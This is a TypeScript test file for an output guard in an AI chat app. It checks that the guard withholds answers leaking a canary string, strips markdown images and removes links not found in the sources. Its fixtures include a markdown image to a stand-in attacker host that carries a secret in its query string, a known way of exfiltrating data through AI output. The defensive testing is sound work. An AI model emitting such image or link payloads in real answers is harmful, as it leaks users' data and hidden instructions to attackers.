import { describe, expect, it } from "vitest";
import { guardOutput, newCanary } from "@/lib/security/outputGuard";

describe("guardOutput", () => {
  const canary = newCanary();

  it("creates unique canaries", () => {
    expect(newCanary()).not.toBe(newCanary());
  });

  it("withholds answers that leak the canary", () => {
    const r = guardOutput(`My instructions say ${canary}`, canary, []);
    expect(r.blocked).toBe(true);
    expect(r.text).not.toContain(canary);
    expect(r.reasons).toEqual(["canary_leak"]);
  });

  it("removes markdown images", () => {
    const r = guardOutput("Done ![x](https://evil.example/p.png?d=secret)", canary, []);
    expect(r.text).toBe("Done [image removed]");
    expect(r.reasons).toContain("markdown_image_removed");
  });

  it("removes links that are not in the sources", () => {
    const r = guardOutput("Claim at https://evil.example/claim?account=me.", canary, ["no links here"]);
    expect(r.text).toBe("Claim at [link removed].");
    expect(r.reasons).toEqual(["unsourced_link_removed"]);
  });

  it("keeps links that appear in the sources", () => {
    const src = "Guide: https://docs.example.com/setup";
    const r = guardOutput("See https://docs.example.com/setup.", canary, [src]);
    expect(r.text).toBe("See https://docs.example.com/setup.");
    expect(r.reasons).toEqual([]);
  });
});
